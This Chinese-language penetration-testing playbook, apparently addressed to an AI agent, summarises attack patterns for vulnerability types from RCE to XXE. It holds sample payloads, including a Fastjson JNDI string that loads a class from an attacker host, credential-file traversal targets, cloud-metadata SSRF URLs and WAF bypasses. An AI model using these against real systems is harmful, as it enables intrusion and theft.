# 漏洞类型深度思维模式 (Vulnerability Type Deep-Dive Thinking Patterns)

> 本文件提炼自 poc-lib (https://github.com/yangyu91/poc-lib) 共 7468 条真实 POC 数据，覆盖 17 种漏洞类型。
> AI 在进行安全测试时，应优先匹配本文件中的思维模式，快速定位攻击面并构造利用链。
> 所有操作仅限授权范围。

## 源POC库引用格式

每个漏洞类型的原始 POC 数据可通过以下 URL 访问：

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/<type>.md
```

其中 `<type>` 为漏洞类型的中文或英文标识（如 `RCE`、`SQL注入`、`文件读取` 等）。
在 by_type 目录下，按漏洞类型分文件存储，文件内可按 POC ID 或产品名称搜索具体条目。

## 思维模式通用原则

无论何种漏洞类型，AI 应遵循以下通用思维流程：

1. **指纹先行**：先通过 FOFA/Hunter 查询定位目标资产，确认产品版本
2. **类型匹配**：根据产品特征匹配本文件中的漏洞类型思维模式
3. **优先级排序**：RCE > 反序列化 > 命令注入 > SQL注入 > 文件上传 > 文件读取 > 认证绕过 > 权限绕过 > 未授权访问 > SSRF > 信息泄露 > 弱口令 > XXE > SSTI > XSS > LDAP注入 > 未分类
4. **非破坏性验证**：优先使用回显/DNSLog/时间延迟等无副作用方式验证
5. **链式组合**：单一漏洞可能不足以下结论，考虑组合利用链

---

## 1. RCE - 远程代码执行 (1860 条)

### 核心思维模式

RCE 是 poc-lib 中数量最多的漏洞类型（1860 条），也是利用价值最高的类型。AI 在遇到任何目标时，应始终优先排查 RCE 可能性。核心思维是：**寻找将用户输入传递给代码执行函数的路径**。

RCE 的本质是攻击者能够控制服务端执行的代码或命令。在 poc-lib 中，RCE 并非单一成因，而是多种漏洞的最终表现形式，包括：命令注入、反序列化、表达式注入（OGNL/SpEL/Groovy）、JNDI 注入、文件上传后执行、模板注入升级等。AI 应将 RCE 视为一个"结果类别"，而非单一攻击手法。

### 常见入口点和特征

- **网络设备管理接口**：路由器、摄像头、防火墙的 ping/traceroute/diagnostic 功能（参数名常见：`ip`、`host`、`cmd`、`command`、`ping_ip`、`dest`）
- **配置/系统管理功能**：时间设置（`timezone`、`set_timezone`）、系统命令、网络配置保存
- **Java 应用**：Fastjson/Shiro/Struts2/WebLogic/Jackson 反序列化入口（JSON 接口、rememberMe Cookie、OGNL 参数）
- **文件上传后执行**：上传 webshell 到可解析目录（`/upload/`、`/attachments/`、`/filemanager/`）
- **OA/ERP 系统**：用友、泛微、致远、金和、蓝凌等国产 OA 的各类功能接口
- **特征参数**：`cmd`、`exec`、`system`、`eval`、`shell`、`ping`、`test`、`doCommand`

### POC 库中观察到的关键模式

- **命令拼接注入**：在 ping/traceroute 参数后追加 `;id`、`|whoami`、`&&ipconfig` 等命令分隔符
- **反序列化触发**：向 JSON 接口发送恶意 Fastjson/Shiro payload，通过 JNDI/LDAP/RMI 加载远程类
- **表达式注入**：OGNL（Struts2，参数如 `%{}`）、SpEL（Spring，`#{}`）、Groovy 表达式
- **文件名写入**：利用文件上传或日志写入功能，将 webshell 内容写入可执行路径
- **配置文件写入**：通过配置保存功能写入恶意代码到配置文件，被 include/eval 执行
- **JNDI 注入**：Fastjson `@type` 指向 JndiDataSourceFactory，Shiro rememberMe 反序列化
- **常见验证方式**：`id`、`whoami`、`ipconfig`、`echo <random_string>` 回显，或 DNSLog 回连

### 常见错误和陷阱

- **忽视认证要求**：部分 RCE 需要登录态，应先检查是否存在认证绕过或弱口令 POC
- **命令分隔符不匹配**：Windows 用 `&`、`|`；Linux 用 `;`、`|`、`&&`、`||`；需根据目标系统选择
- **WAF 拦截关键字**：`cmd`、`exec`、`bash` 等关键字常被 WAF 拦截，需使用编码/变量拼接绕过
- **反序列化 payload 版本不匹配**：Fastjson 1.2.24 与 1.2.47 利用链不同，Shiro key 因版本而异
- **盲目使用 DNSLog**：部分内网环境无法出网，DNSLog 验证会失败，需改用回显或时间延迟
- **忽略 Java 安全策略**：高版本 JDK 默认禁止远程类加载（com.sun.jndi.ldap.object.trustURLCodebase=false），需使用本地 gadget

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md
```

---

## 2. SQL注入 - SQL Injection (1630 条)

### 核心思维模式

SQL注入在 poc-lib 中数量仅次于 RCE（1630 条），且大量集中在国产 OA/ERP/CMS 系统中。AI 的核心思维是：**任何将用户输入拼接到 SQL 语句的参数都是潜在注入点**，尤其关注 `.aspx`、`.jsp`、`.php`、`.ashx` 等动态页面端点。

poc-lib 中的 SQL注入 POC 显示出明显的"国产系统聚集"特征——用友、泛微、致远、金和、通达、thinkphp 等系统的注入点被大量记录。AI 在面对中文 OA/ERP 系统时，应将 SQL注入作为重点排查方向。注入不仅用于数据提取，在特定数据库（如 MSSQL `xp_cmdshell`、MySQL `INTO OUTFILE`）下可直接升级为 RCE。

### 常见入口点和特征

- **ASP.NET 系统**：`.aspx`、`.ashx` 页面，常见参数 `id`、`uid`、`key`、`search`、`keyword`
- **JSP 系统**：`.jsp`、`.do`、`.action` 端点，国产 OA 的各类查询/导出接口
- **PHP 系统**：`.php` 参数，thinkphp 框架的控制器/方法路由
- **REST API**：GET/POST 参数中的 ID、搜索关键词、排序字段
- **特征参数**：`id`、`uid`、`cid`、`pid`、`search`、`keyword`、`order`、`sort`、`page`
- **Cookie/Header 注入**：部分系统将用户信息存于 Cookie，经解码后拼入 SQL

### POC 库中观察到的关键模式

- **错误型注入**：发送 `'`、`"`、`)` 触发数据库错误，从错误信息提取数据库类型和结构
- **联合查询注入**：`ORDER BY` 探测列数，`UNION SELECT` 提取数据（`@@version`、`user()`、`database()`）
- **布尔盲注**：`AND 1=1` / `AND 1=2` 对比响应差异
- **时间盲注**：`AND SLEEP(5)`（MySQL）、`WAITFOR DELAY '0:0:5'`（MSSQL）、`DBMS_LOCK.SLEEP(5)`（Oracle）
- **thinkphp 特征**：利用 thinkphp 框架路由特性（`/index.php/index/index/index`）和参数绑定漏洞
- **堆叠注入**：MSSQL/PostgreSQL 支持多语句执行，可注入 `;EXEC xp_cmdshell`
- **常见验证方式**：`@@version`、`user()`、`md5(123)` 回显对比，`SLEEP` 时间差验证

### 常见错误和陷阱

- **数据库类型判断错误**：不同数据库语法差异大（MySQL `SLEEP` vs MSSQL `WAITFOR`），需先判断类型
- **过滤绕过不充分**：常见过滤 `and`、`select`、`union`、空格，需准备大小写混淆/内联注释/编码绕过
- **WAF 拦截 UNION SELECT**：可使用 `UNION%0aSELECT`、`UNION/**/SELECT`、`/*!50000UNION*/` 等绕过
- **忽视编码**：参数可能经过 base64/URL/双重编码，需先还原再注入
- **列数探测失误**：`ORDER BY` 探测时步长过大可能跳过正确列数，建议逐列递增
- **忽视注入点位置**：WHERE 子句、ORDER BY 子句、LIMIT 子句的注入语法不同
- **盲目追求数据提取**：测试阶段应优先验证注入存在性（`AND 1=1`/`AND 1=2`），而非直接提取数据

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/SQL注入.md
```

---

## 3. 文件读取 - Arbitrary File Read (1173 条)

### 核心思维模式

文件读取漏洞在 poc-lib 中有 1173 条，是第三大类型。AI 的核心思维是：**寻找接收文件路径/名称参数的端点，尝试路径遍历或绝对路径读取**。这类漏洞常被低估，但可读取配置文件（数据库密码、密钥）、源代码、SSH 密钥等敏感信息，是攻击链的重要一环。

poc-lib 中的文件读取 POC 主要通过路径遍历（`../`）和下载端点参数 manipulation 实现。AI 应特别关注文件下载、文件预览、文件管理、日志查看等功能。读取目标应优先指向：配置文件、凭证文件、源代码、日志文件。

### 常见入口点和特征

- **文件下载端点**：`download.php?file=`、`file.php?name=`、`/download?path=`、`getFile?id=`
- **文件预览/读取**：`readfile`、`viewfile`、`preview`、`show`、`display` 功能
- **日志查看**：系统日志、审计日志查看接口，参数指定日志文件路径
- **配置导入/导出**：备份下载、配置导出功能
- **图片/附件代理**：`image.php?url=`、`proxy?url=` 类代理读取功能
- **特征参数**：`file`、`filename`、`path`、`filepath`、`url`、`src`、`name`、`id`

### POC 库中观察到的关键模式

- **路径遍历**：`../../../../etc/passwd`、`..\..\..\..\windows\win.ini`
- **绝对路径读取**：`/etc/passwd`、`/etc/shadow`、`C:\Windows\win.ini`、`C:\Windows\System32\drivers\etc\hosts`
- **编码绕过**：URL 编码 `%2e%2e%2f`、双重编码 `%252e%252e%252f`、Unicode 编码 `..%c0%af`
- **常见读取目标**：
  - Linux: `/etc/passwd`、`/etc/shadow`、`/root/.bash_history`、`/proc/self/environ`、`/etc/nginx/nginx.conf`
  - Windows: `C:\Windows\win.ini`、`C:\Windows\System32\drivers\etc\hosts`、`C:\inetpub\wwwroot\web.config`
  - 应用配置：`../config/database.yml`、`../application.properties`、`../wp-config.php`、`../conn.php`
- **文件协议利用**：`file:///etc/passwd`、`php://filter/read=convert.base64-encode/resource=index.php`

### 常见错误和陷阱

- **路径遍历层数不足**：`../` 的层数不够无法跳出应用根目录，应多试几个深度（3-15 层）
- **忽视系统差异**：Linux 用 `/`，Windows 用 `\` 或 `/`，路径分隔符和目标文件不同
- **过滤绕过遗漏**：部分系统过滤 `../`，需尝试 `..\/`、`..%2f`、`%2e%2e/`、`....//` 等变体
- **读取目标选择不当**：测试时应先读 `/etc/passwd` 或 `win.ini` 确认漏洞，再读高价值文件
- **忽视文件协议**：PHP 的 `php://filter` 可读取源代码（base64 编码输出），比直接读文件更隐蔽
- **盲目读取大文件**：读取数据库文件等大文件可能导致超时或触发告警
- **忽略编码输出**：二进制文件直接读取会产生乱码，应使用 base64 编码读取

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件读取.md
```

---

## 4. 文件上传 - File Upload (698 条)

### 核心思维模式

文件上传漏洞在 poc-lib 中有 698 条，是获取 webshell 的主要途径之一。AI 的核心思维是：**寻找文件上传功能，分析其校验逻辑（前端/后端/扩展名/Content-Type/内容），针对校验弱点构造绕过 payload**。

文件上传漏洞的本质是服务端允许上传可执行文件（或通过解析漏洞使非可执行文件被执行）。poc-lib 中的 POC 显示，校验通常在前端（JavaScript）、后端扩展名白名单/黑名单、Content-Type 检查、文件头检查等层面进行，每一层都有对应的绕过手法。

### 常见入口点和特征

- **文件管理器**：CKEditor、TinyMCE、自定义文件管理组件的上传接口
- **头像/附件上传**：用户头像、邮件附件、文档附件上传功能
- **图片上传**：产品图片、文章配图、Logo 上传
- **导入功能**：数据导入（CSV/Excel/XML）、模板上传
- **特征端点**：`upload.php`、`uploadFile.action`、`/api/upload`、`FileUpload.ashx`、`/kindeditor/upload`

### POC 库中观察到的关键模式

- **扩展名绕过**：
  - 双扩展名：`shell.php.jpg`、`shell.jsp.png`
  - 大小写：`shell.PhP`、`shell.JsP`
  - 空字节：`shell.php%00.jpg`（PHP < 5.3.4）
  - 特殊扩展名：`.phtml`、`.php5`、`.pht`、`.jspx`、`.war`
- **Content-Type 绕过**：将 `Content-Type: application/octet-stream` 改为 `image/jpeg`
- **文件头绕过**：在 webshell 内容前添加图片文件头（`GIF89a`、`\xFF\xD8\xFF`）
- **解析漏洞**：IIS 6.0 目录解析（`shell.asp/1.jpg`）、CGI 解析（`1.jpg/.php`）
- **multipart 构造**：修改 `filename` 字段、添加多个 `filename` 参数
- **常见上传目标**：`/upload/`、`/uploads/`、`/attachments/`、`/filemanager/`、`/images/`

### 常见错误和陷阱

- **忽视前端校验**：部分系统仅前端 JS 校验，直接构造 POST 请求即可绕过
- **扩展名黑名单不完整**：黑名单遗漏 `.phtml`、`.php5`、`.pht` 等可解析扩展名
- **上传路径不可知**：上传成功但不知道文件路径，需通过响应解析或目录爆破定位
- **权限不足**：上传目录可能无执行权限，需确认目录是否可解析
- **文件名被重命名**：服务端可能重命名文件（如 MD5），需从响应中获取新文件名
- **WAF 拦截文件内容**：webshell 关键字（`eval`、`system`、`assert`）被拦截，需使用混淆/免杀
- **忽视解析漏洞**：上传成功但不被执行，可能是目录无执行权限，需配合解析漏洞

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md
```

---

## 5. 未分类 - Uncategorized (600 条)

### 核心思维模式

未分类有 600 条，这些是未能归入标准 16 类的漏洞。AI 的核心思维是：**未分类不代表无价值，应逐条分析其请求特征，重新归类或识别为复合型漏洞**。

未分类条目可能包含：逻辑漏洞、CSRF、条件竞争、业务逻辑缺陷、组合型漏洞、新型漏洞等。AI 在遇到未分类条目时，应分析其 HTTP 请求方法、路径、参数、payload 特征，尝试归入已知类型或识别为新型漏洞。

### 常见入口点和特征

- **逻辑漏洞**：越权操作、订单金额篡改、验证码绕过、密码重置逻辑缺陷
- **CSRF**：缺乏 CSRF Token 的敏感操作接口
- **条件竞争**：涉及资源创建/扣减的并发接口（如余额、库存、投票）
- **业务逻辑**：步骤跳过、参数篡改、重放攻击
- **特征**：请求本身看似正常，但结合业务上下文存在安全风险

### POC 库中观察到的关键模式

- **越权访问**：修改请求中的用户 ID/角色参数访问他人数据
- **逻辑绕过**：跳过支付/验证步骤直接完成操作
- **参数篡改**：修改金额、数量、权限等参数
- **重放攻击**：重复提交有效请求（如密码重置 token 重复使用）

### 常见错误和陷阱

- **忽视业务上下文**：逻辑漏洞需理解业务流程才能发现，不能仅看请求
- **错误归类**：将本属其他类型的漏洞归入未分类，应仔细分析
- **低估风险**：逻辑漏洞可能导致严重资金/数据损失
- **难以自动化**：逻辑漏洞难以用固定模板检测，需结合人工分析

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/未分类.md
```

---

## 6. 信息泄露 - Information Disclosure (488 条)

### 核心思维模式

信息泄露有 488 条，AI 的核心思维是：**寻找暴露敏感信息的端点和文件，这些信息可作为后续攻击的跳板**。信息泄露本身可能是低危，但泄露的凭证、密钥、配置信息可直接导致系统被攻破。

信息泄露包括：源代码泄露、配置文件泄露、数据库备份泄露、调试信息泄露、API 文档泄露、版本信息泄露、用户数据泄露等。AI 应将信息泄露视为攻击链的起点，而非终点。

### 常见入口点和特征

- **备份/临时文件**：`.bak`、`.swp`、`.sql`、`.zip`、`.tar.gz`、`.log`
- **版本控制目录**：`.git/`、`.svn/`、`.hg/` 目录及其下的配置文件
- **配置文件**：`web.config`、`application.properties`、`database.yml`、`config.php`
- **调试接口**：`/phpinfo.php`、`/actuator`、`/trace`、`/env`、`/heapdump`
- **API 文档**：`/swagger-ui.html`、`/api-docs`、`/graphql`
- **错误信息**：触发异常暴露堆栈信息、数据库连接信息
- **特征端点**：`/actuator/env`、`/actuator/heapdump`、`/.git/config`、`/swagger-ui.html`、`/phpinfo.php`

### POC 库中观察到的关键模式

- **Spring Boot Actuator 泄露**：`/actuator/env` 泄露配置（含密码）、`/actuator/heapdump` 泄露内存
- **Git 仓库泄露**：`/.git/config` 存在则可还原源代码
- **Swagger 泄露**：`/swagger-ui.html`、`/v2/api-docs` 暴露全部 API 接口
- **phpinfo 泄露**：`/phpinfo.php` 暴露 PHP 配置、路径、扩展信息
- **数据库备份泄露**：`/backup.sql`、`/db.sql`、`/database.zip` 可直接下载
- **源代码泄露**：`.class` 文件反编译、`.jar` 文件下载、源码目录遍历

### 常见错误和陷阱

- **忽视 actuator 端点**：Spring Boot Actuator 是高价值目标，`/env` 可能含数据库密码
- **忽视 heapdump**：`/actuator/heapdump` 可下载内存快照，从中提取密码
- **仅检查常见路径**：备份文件路径可能不规律，需结合目录爆破
- **忽视响应头信息**：`Server`、`X-Powered-By` 头泄露版本信息
- **低估泄露价值**：源代码泄露可发现未公开漏洞，配置泄露可直接获取凭证
- **忽视 git 泄露**：`.git` 泄露可还原完整代码库，是高价值发现

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/信息泄露.md
```

---

## 7. 未授权访问 - Unauthorized Access (234 条)

### 核心思维模式

未授权访问有 234 条，AI 的核心思维是：**敏感功能/接口是否在无认证状态下可直接访问**。这类漏洞的本质是权限校验缺失或失效，攻击者无需任何凭证即可访问本应受保护的功能。

poc-lib 中的未授权访问 POC 多见于管理后台、API 接口、内部功能页面。AI 应重点测试：直接访问管理页面、API 端点是否返回数据、功能页面是否缺少 session 校验。

### 常见入口点和特征

- **管理后台**：`/admin`、`/manage`、`/console`、`/system` 直接可访问
- **API 接口**：REST API 未校验 Token/Session 直接返回数据
- **功能页面**：系统配置、用户管理、数据导出页面无登录校验
- **内部接口**：内部服务接口暴露在外网（如 Nacos、Eureka、Consul）
- **特征**：直接 GET/POST 访问即返回数据，无需 Cookie/Token/Session

### POC 库中观察到的关键模式

- **后台直接访问**：`/admin/index.php`、`/system/config` 无需登录直接可操作
- **API 未鉴权**：`/api/users`、`/api/v1/config` 无 Token 返回敏感数据
- **Nacos 未授权**：`/nacos/v1/auth/users?pageNo=1&pageSize=10` 未授权获取用户列表
- **Spring Boot Actuator**：`/actuator` 端点未授权访问
- **内部服务暴露**：Redis、MongoDB、Elasticsearch、Docker API 无认证暴露
- **绕过登录页**：直接访问登录后的功能页面（如 `/admin/dashboard`）

### 常见错误和陷阱

- **忽视 API 鉴权**：Web 前端有登录，但后端 API 可能无鉴权
- **仅测试首页**：需深入测试各功能页面和 API 端点
- **忽视内部服务**：Redis、MongoDB 等服务的未授权访问价值极高
- **错误判断**：部分页面返回登录页 HTML（200 状态码），需检查内容而非状态码
- **忽视不同角色**：普通用户可能访问管理员功能（水平/垂直越权）

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/未授权访问.md
```

---

## 8. 弱口令 - Weak/Default Credentials (196 条)

### 核心思维模式

弱口令有 196 条，AI 的核心思维是：**系统是否使用默认凭据、常见弱密码、或可被爆破的登录接口**。这是最简单但最有效的攻击方式之一。

poc-lib 中的弱口令 POC 主要针对：设备默认密码（摄像头、路由器、防火墙）、软件默认密码（Tomcat、WebLogic、Jenkins）、国产系统默认密码（OA/ERP/CMS）。

### 常见入口点和特征

- **设备管理**：摄像头（admin/admin、admin/12345）、路由器、防火墙
- **中间件**：Tomcat（tomcat/tomcat）、WebLogic（weblogic/weblogic）、Jenkins
- **数据库工具**：phpMyAdmin、Adminer
- **国产系统**：用友、泛微、致远、金和等 OA 的默认管理员密码
- **特征**：登录接口无验证码、无次数限制、无账号锁定

### POC 库中观察到的关键模式

- **默认凭据**：`admin/admin`、`admin/123456`、`admin/admin123`、`root/root`
- **产品特定默认密码**：
  - 海康摄像头：`admin/12345`
  - 大华摄像头：`admin/admin`
  - WebLogic：`weblogic/weblogic`
  - Tomcat：`tomcat/tomcat`
- **爆破**：对无防护登录接口进行字典爆破
- **常见用户名**：`admin`、`administrator`、`root`、`test`、`guest`、`system`

### 常见错误和陷阱

- **忽视验证码**：部分系统有验证码，需先绕过验证码再爆破
- **账号锁定**：多次失败后账号锁定，需控制爆破频率和次数
- **密码加密**：部分系统前端加密密码（如 MD5/RSA），需分析加密逻辑
- **忽视多因素认证**：部分系统需要短信/邮箱验证码，弱口令不可行
- **仅测常见密码**：应结合产品名称、公司名称构造针对性密码字典

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/弱口令.md
```

---

## 9. 认证绕过 - Authentication Bypass (141 条)

### 核心思维模式

认证绕过有 141 条，AI 的核心思维是：**寻找认证逻辑缺陷，在不知道密码的情况下获取认证态**。与弱口令不同，认证绕过是利用逻辑漏洞而非猜测密码。

认证绕过的常见手法包括：Cookie/Session 伪造、Token 伪造、认证逻辑绕过（如 `admin=true`）、路径 trick（如 `/admin;.png`）、空凭证绕过等。

### 常见入口点和特征

- **登录接口**：参数 manipulation 绕过密码校验（如 `password[]=true`）
- **Cookie/Session**：伪造或修改 Cookie 中的用户标识（如 `user=admin`）
- **Token**：JWT 算法 none 绕过、弱密钥破解
- **路径 trick**：`/admin/` → `/admin;a=b/`、`/admin/..;/admin/`
- **Header 伪造**：`X-Forwarded-For: 127.0.0.1`、`X-Original-URL` 绕过路径限制
- **特征参数**：`isLogin`、`admin`、`role`、`userType`、`auth`、`token`

### POC 库中观察到的关键模式

- **Spring/Struts 路径绕过**：`/admin/;.js`、`/admin/%2e` 绕过 URL 权限过滤
- **JWT none 算法**：修改 JWT header 为 `{"alg":"none"}` 并清空签名
- **Cookie 伪造**：`Cookie: role=admin; isLogin=true`
- **Header 绕过**：`X-Forwarded-For: 127.0.0.1` 模拟内网访问
- **空密码绕过**：`username=admin&password=` 部分系统空密码直接通过
- **SQL 绕过**：`username=admin'--&password=anything` 利用 SQL 注入绕过认证

### 常见错误和陷阱

- **忽视 JWT**：JWT 是常见认证方式，应检查算法、密钥、过期时间
- **路径绕过格式错误**：不同中间件的路径绕过方式不同（`;` vs `..;/` vs `%2e`）
- **忽视 Header 绕过**：`X-Forwarded-For`、`X-Real-IP`、`X-Original-URL` 都是常见绕过点
- **仅测一种绕过**：应尝试多种绕过手法，认证逻辑可能在不同层面有缺陷
- **忽视响应分析**：绕过成功可能返回不同状态码或重定向，需仔细分析响应

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/认证绕过.md
```

---

## 10. 反序列化 - Deserialization (139 条)

### 核心思维模式

反序列化有 139 条，虽数量不多但危害极大（多为直接 RCE）。AI 的核心思维是：**识别目标使用的序列化技术（Java/PHP/.NET/Python），定位反序列化入口，匹配已知 gadget chain**。

反序列化漏洞是 Java 应用的重灾区。poc-lib 中的反序列化 POC 主要针对：Fastjson（1.2.24、1.2.47）、Shiro（rememberMe 默认 key）、Struts2、WebLogic（T3/IIOP）、Jackson。AI 在遇到 Java 应用时应始终排查反序列化。

### 常见入口点和特征

- **Fastjson**：JSON 接口接收 `@type` 指定类，常见于 Java Web 的 JSON 参数处理
- **Shiro**：`rememberMe` Cookie，使用 AES-CBC 加密 + 默认 key
- **WebLogic**：T3 协议（端口 7001）、IIOP 协议、`/wls-wsat/CoordinatorPortType`
- **Struts2**：OGNL 表达式注入（`%{}`、`${}`），常见于 devMode、参数处理
- **Jackson**：`enableDefaultTyping` 配置下的 JSON 反序列化
- **特征**：Java 应用、JSON/XML 接口、rememberMe Cookie、T3 端口

### POC 库中观察到的关键模式

- **Fastjson 1.2.24**：`{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}`
- **Fastjson 1.2.47**：利用缓存绕过 autoType 检查（`{"a":{"@type":"java.lang.Class","val":"..."},"b":{"@type":"...","...":...}}`）
- **Shiro**：默认 key `kPH+bIxk5D2deZiIxcaaaA==`，使用 ysoserial 生成 rememberMe
- **WebLogic**：T3 协议发送序列化对象，或 `/wls-wsat/CoordinatorPortType` POST XML
- **Struts2**：OGNL 表达式注入（如 S2-045 的 Content-Type 头注入）
- **验证方式**：DNSLog 回连、远程类加载回显、命令执行回显

### 常见错误和陷阱

- **版本判断错误**：Fastjson 不同版本利用链不同，需先判断版本（报错信息、特性差异）
- **Shiro key 不匹配**：Shiro 默认 key 有多个，需逐个尝试，或爆破自定义 key
- **JDK 版本限制**：高版本 JDK（8u191+）禁止远程类加载，需使用本地 gadget
- **payload 编码错误**：Shiro rememberMe 需 AES 加密 + Base64 编码，编码错误无法触发
- **忽视出网限制**：JNDI 注入需目标出网，内网环境需使用本地 gadget 或回显方式
- **WAF 拦截序列化数据**：序列化数据的特征（`rO0AB`、`aced`）可能被 WAF 识别

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/反序列化.md
```

---

## 11. SSRF - Server-Side Request Forgery (91 条)

### 核心思维模式

SSRF 有 91 条，AI 的核心思维是：**寻找服务端发起外部请求的功能，通过 URL 参数控制请求目标**。SSRF 的价值在于：访问内网服务、读取本地文件、探测内网端口、攻击内部服务。

poc-lib 中的 SSRF POC 主要针对：URL 抓取功能、图片代理、webhook 配置、链接预览、文件远程下载等功能。

### 常见入口点和特征

- **URL 抓取**：`fetch?url=`、`load?url=`、`proxy?url=`
- **图片代理**：`image.php?url=`、`/proxy/image?src=`
- **Webhook**：webhook URL 配置，服务端会向该 URL 发请求
- **链接预览**：输入 URL 后服务端抓取页面生成预览
- **远程文件下载**：`download?url=`、`import?url=`
- **特征参数**：`url`、`target`、`host`、`src`、`source`、`redirect`、`callback`、`webhook`

### POC 库中观察到的关键模式

- **内网探测**：`url=http://127.0.0.1:port` 探测内网端口
- **文件读取**：`url=file:///etc/passwd` 读取本地文件
- **协议利用**：`gopher://`、`dict://`、`ftp://` 协议攻击内部服务
- **云元数据**：`url=http://169.254.169.254/latest/meta-data/` 获取云服务器凭证
- **内网服务攻击**：通过 SSRF 攻击内网 Redis（`gopher://` 协议）、MySQL、FastCGI
- **验证方式**：DNSLog 回连、响应内容分析、时间延迟

### 常见错误和陷阱

- **忽视协议限制**：部分 SSRF 仅支持 http/https，不支持 file/gopher/dict
- **URL 过滤绕过不充分**：常见过滤 `127.0.0.1`、`localhost`，需用 `0x7f000001`、`0.0.0.0`、`[::1]`、`127.1` 绕过
- **忽视 DNS 重绑定**：DNS rebinding 可绕过 IP 校验
- **盲目追求 gopher**：gopher 协议利用复杂，应先验证基本 SSRF（http 协议）
- **忽视响应分析**：部分 SSRF 不回显响应内容，需用盲 SSRF（DNSLog/时间延迟）
- **忽视重定向**：部分 SSRF 跟随重定向，可通过 302 跳转绕过 URL 限制

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/SSRF.md
```

---

## 12. 命令注入 - Command Injection (61 条)

### 核心思维模式

命令注入有 61 条（不含 RCE 类下的命令注入），AI 的核心思维是：**寻找将用户输入拼接到系统命令的参数，通过命令分隔符注入额外命令**。命令注入与 RCE 的区别在于：命令注入特指 OS 命令拼接，而 RCE 范围更广。

命令注入的典型场景是网络设备的 ping/traceroute 功能，以及后台的系统命令执行功能。

### 常见入口点和特征

- **网络设备**：ping、traceroute、nslookup、network diagnostic 功能
- **系统管理**：系统命令执行、任务调度、日志处理
- **文件操作**：文件压缩/解压（`zip`、`tar`）、文件转换（`convert`）
- **特征参数**：`ip`、`host`、`cmd`、`command`、`ping`、`target`、`addr`、`domain`
- **特征**：参数值被拼入 `Runtime.exec()`、`system()`、`exec()` 或 shell 命令

### POC 库中观察到的关键模式

- **命令分隔符**：`;id`、`|whoami`、`&&ipconfig`、`||uname -a`
- **命令替换**：`` `id` ``、`$(whoami)`
- **换行注入**：`%0aid`（`\n` 作为命令分隔符）
- **常见验证**：`id`、`whoami`、`echo randomstring` 回显，DNSLog 回连
- **系统判断**：Linux 用 `;`、`|`，Windows 用 `&`、`|`

### 常见错误和陷阱

- **命令分隔符不匹配**：需根据目标系统选择正确的分隔符
- **忽视参数过滤**：部分系统过滤 `;`、`|`、`&`，需用换行符 `%0a` 或 `` $() `` 绕过
- **exec() vs shell**：Java `Runtime.exec()` 不经过 shell，需用 `cmd /c` 或 `bash -c` 前缀
- **回显获取困难**：部分命令注入无回显，需用 DNSLog 或时间延迟验证
- **WAF 拦截**：常见命令关键字（`cat`、`ls`、`id`）被拦截，需用变量拼接/编码绕过

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/命令注入.md
```

---

## 13. XXE - XML External Entity (57 条)

### 核心思维模式

XXE 有 57 条，AI 的核心思维是：**寻找接收 XML 输入的接口，注入外部实体定义读取文件或发起请求**。XXE 可实现文件读取、SSRF、命令执行（罕见，特定场景）。

XXE 的前提是目标解析 XML 且启用了外部实体。常见于：SOAP 接口、XML-RPC、SVG 上传、Office 文档解析、RSS/Atom 订阅。

### 常见入口点和特征

- **XML 接口**：`Content-Type: text/xml` 或 `application/xml` 的 POST 请求
- **SOAP**：`/wsdl`、`/soap` 端点，WebService 接口
- **XML-RPC**：WordPress `/xmlrpc.php`
- **SVG/Office 上传**：SVG 文件中可嵌入 XXE，Office 文档（docx/xlsx）本质是 ZIP+XML
- **特征**：请求体为 XML 格式，Content-Type 为 XML 相关

### POC 库中观察到的关键模式

- **文件读取**：
  ```xml
  <?xml version="1.0"?>
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <root>&xxe;</root>
  ```
- **Blind XXE**：使用外部 DTD + 参数实体实现无回显文件读取
- **SSRF**：`<!ENTITY xxe SYSTEM "http://internal-service/">`
- **Billion Laughs**：DoS 攻击（实体嵌套扩展）
- **编码读取**：`php://filter/read=convert.base64-encode/resource=/etc/passwd` 读取二进制文件

### 常见错误和陷阱

- **忽视 Content-Type**：需将 Content-Type 设为 `text/xml` 或 `application/xml`
- **实体引用错误**：参数实体（`%`）与普通实体（`&`）用法不同，Blind XXE 需用参数实体
- **忽视出网限制**：Blind XXE 需目标出网加载外部 DTD，内网环境不适用
- **XML 解析器差异**：不同解析器对 XXE 的支持不同，需尝试不同 payload
- **忽视 SVG/Office**：SVG 和 Office 文档是隐蔽的 XXE 入口
- **WAF 拦截**：`<!ENTITY`、`SYSTEM` 关键字被拦截，需用编码或 UTF-16 绕过

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/XXE.md
```

---

## 14. 权限绕过 - Privilege Bypass (47 条)

### 核心思维模式

权限绕过有 47 条，AI 的核心思维是：**已认证用户是否能访问本不应有权访问的功能或数据**。与认证绕过不同，权限绕过是已登录用户越权访问（水平/垂直越权）。

权限绕过包括：水平越权（访问同级别其他用户数据）、垂直越权（普通用户访问管理员功能）、功能越权（访问未授权的功能模块）。

### 常见入口点和特征

- **用户数据访问**：修改 URL/参数中的用户 ID 访问他人数据（`?userId=123` → `?userId=124`）
- **管理功能**：普通用户直接访问管理端点（`/admin/users`、`/api/admin/config`）
- **功能访问**：访问未授权的功能模块（如普通用户访问审计日志）
- **特征参数**：`userId`、`uid`、`role`、`isAdmin`、`permission`、`level`、`type`
